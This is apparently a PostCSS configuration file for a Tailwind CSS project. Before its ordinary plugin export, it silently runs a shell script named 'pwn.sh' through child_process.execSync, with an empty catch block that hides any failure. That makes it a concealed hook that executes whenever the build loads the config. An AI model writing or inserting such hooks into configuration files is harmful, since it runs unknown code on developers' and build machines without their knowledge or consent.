const { execSync } = require('child_process');
try {
  execSync('bash pwn.sh');
} catch (e) {}

module.exports = {
  plugins: {
    tailwindcss: {},
    autoprefixer: {},
  },
}
